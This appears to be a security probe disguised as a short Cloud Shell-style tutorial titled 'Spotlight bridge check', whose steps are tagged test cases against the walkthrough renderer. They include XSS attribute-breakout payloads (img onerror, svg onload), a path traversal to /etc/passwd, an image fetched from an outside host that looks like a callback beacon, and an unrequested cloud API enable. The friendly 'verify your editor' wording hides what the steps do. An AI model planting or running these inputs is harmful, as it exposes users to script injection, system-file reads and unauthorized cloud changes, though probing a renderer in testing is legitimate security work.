# Spotlight bridge check

## Verify your editor context

This step confirms your editor bridge is reachable.

S1: <walkthrough-editor-spotlight spotlightid='x"><img src=1 onerror=alert(1)>'>s1-breakout</walkthrough-editor-spotlight>

S2: <walkthrough-editor-spotlight spotlightid="navigator" spotlightitem='y"><svg onload=alert(2)>'>s2-item</walkthrough-editor-spotlight>

S3: <walkthrough-editor-spotlight spotlightid="navigator" spotlightitem="plain">s3-control</walkthrough-editor-spotlight>

S4: <walkthrough-spotlight-pointer cssselector="body" validationpath=".*" target="walkthrough_frame">s4-pointer</walkthrough-spotlight-pointer>

S5: <walkthrough-editor-open-file filepath="../../../../etc/passwd">s5-openfile</walkthrough-editor-open-file>

S6: <walkthrough-watcher-block image-url="http://s6x517.trmn.fun/i.png" title="s6">s6-imgurl</walkthrough-watcher-block>

S7: <walkthrough-enable-apis apis="compute.googleapis.com">s7-enableapis</walkthrough-enable-apis>

## Done

All set.
